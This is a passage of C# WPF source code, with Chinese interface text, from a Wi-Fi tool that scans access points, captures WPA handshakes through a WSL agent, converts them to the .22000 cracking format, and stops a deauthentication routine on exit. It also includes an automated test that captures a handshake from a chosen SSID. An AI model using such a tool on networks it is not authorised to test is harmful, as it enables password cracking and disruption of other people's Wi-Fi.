                $"pcap 已保存：{pcapPath}\n但转换为 .22000 失败（抓到的 EAPOL 可能不完整）。\n\n{TrimText(detail, 600)}",
                "部分成功", MessageBoxButton.OK, MessageBoxImage.Warning);
        }
        return false;
    }

    private async void SaveLastButton_Click(object sender, RoutedEventArgs e)
    {
        if (string.IsNullOrEmpty(_lastPcapWsl))
        {
            MessageBox.Show(this, "还没有可保存的抓包。", "提示", MessageBoxButton.OK, MessageBoxImage.Information);
            return;
        }
        await PromptSaveAsync(_lastPcapWsl);
    }

    // ---------------- closing ----------------

#if TEST_NO_ADMIN
    private async Task RunAutoTestAsync()
    {
        string targetSsid = Environment.GetEnvironmentVariable("WIFI_TOOL_AUTOTEST_TARGET") ?? "";
        string saveBase = Environment.GetEnvironmentVariable("WIFI_TOOL_AUTOSAVE_PATH") ?? "";
        string resultPath = Environment.GetEnvironmentVariable("WIFI_TOOL_AUTOTEST_RESULT") ?? "";
        _autoTestSavePath = saveBase;
        Log($"[AUTOTEST] target={targetSsid} save={saveBase}");
        bool ok = false;
        try
        {
            while (_busy) await Task.Delay(100);
            await Task.Delay(500);
            ScanButton.RaiseEvent(new RoutedEventArgs(Button.ClickEvent));
            await Task.Delay(500);
            while (_busy) await Task.Delay(200);
            var ap = _targets.FirstOrDefault(a => string.Equals(a.Ssid, targetSsid, StringComparison.OrdinalIgnoreCase));
            if (ap == null)
            {
                Log("[AUTOTEST] target not found in scan");
            }
            else
            {
                BssidTextBox.Text = ap.Bssid;
                SsidTextBox.Text = ap.Ssid;
                ChannelTextBox.Text = ap.Channel.ToString();
                Log($"[AUTOTEST] selected {ap.Summary}");
                StartCaptureButton.RaiseEvent(new RoutedEventArgs(Button.ClickEvent));
                await Task.Delay(500);
                while (_busy) await Task.Delay(200);
                if (!_captureRunning)
                {
                    Log("[AUTOTEST] capture did not start");
                }
                else
                {
                    var deadline = DateTime.UtcNow.AddSeconds(75);
                    while (DateTime.UtcNow < deadline && !_autoTestDone)
                        await Task.Delay(300);
                    if (_autoTestDone)
                    {
                        ok = _autoTestSaveOk && !string.IsNullOrEmpty(saveBase) && File.Exists(saveBase) &&
                             File.Exists(Path.ChangeExtension(saveBase, ".22000")) &&
                             new FileInfo(Path.ChangeExtension(saveBase, ".22000")).Length > 0;
                    }
                    else
                    {
                        Log("[AUTOTEST] timeout waiting handshake/save");
                    }
                }
            }
        }
        catch (Exception ex)
        {
            Log("[AUTOTEST] exception: " + ex);
        }
        Log("[AUTOTEST RESULT] " + (ok ? "PASS" : "FAIL"));
        try
        {
            if (!string.IsNullOrEmpty(resultPath)) File.WriteAllText(resultPath, ok ? "PASS" : "FAIL");
        }
        catch { }
        // Give the UI/log a moment, then close via normal closing path (which cleans up WSL config/USB).
        await Task.Delay(300);
        Close();
    }
#endif

    private async void Window_Closing(object? sender, CancelEventArgs e)
    {
        if (_cleanupDone) return;
        e.Cancel = true;
        if (_closingInProgress) return;
        _closingInProgress = true;
        _closingHandled = true;
        IsEnabled = false;
        // Let this Closing event return (with Cancel=true) before any re-entrant Close().
        // Without yielding, synchronous cleanup can call Close() inside this event and leave
        // the window cancelled+disabled (appears frozen).
        await Task.Yield();
        Log("正在退出并清理（会停止抓包、断开 USB 直通并恢复原 .wslconfig）...");
        try
        {
            if (_agent != null && _agent.IsRunning)
            {
                try { await _agent.CommandAsync("deauth_stop", null, TimeSpan.FromSeconds(3)); } catch { }
                try { await _agent.CommandAsync("capture_stop", null, TimeSpan.FromSeconds(3)); } catch { }
            }
            await StopAgentAsync();
            await _usbipd.DetachAsync(Log);
            if (File.Exists(AppPaths.WslConfigMarker))
                await _kernel.RestoreAsync(Log);
        }
        catch (Exception ex)
        {
            Log("退出清理时出错: " + ex.Message);
        }
        _cleanupDone = true;
        Close();
    }

    private void AuthorLink_RequestNavigate(object sender, RequestNavigateEventArgs e)
    {
        try
        {
            Process.Start(new ProcessStartInfo(e.Uri.AbsoluteUri) { UseShellExecute = true });
        }
        catch { }
        e.Handled = true;
    }

    private static string TrimText(string s, int max) => s.Length <= max ? s : s[..max] + "...";
}
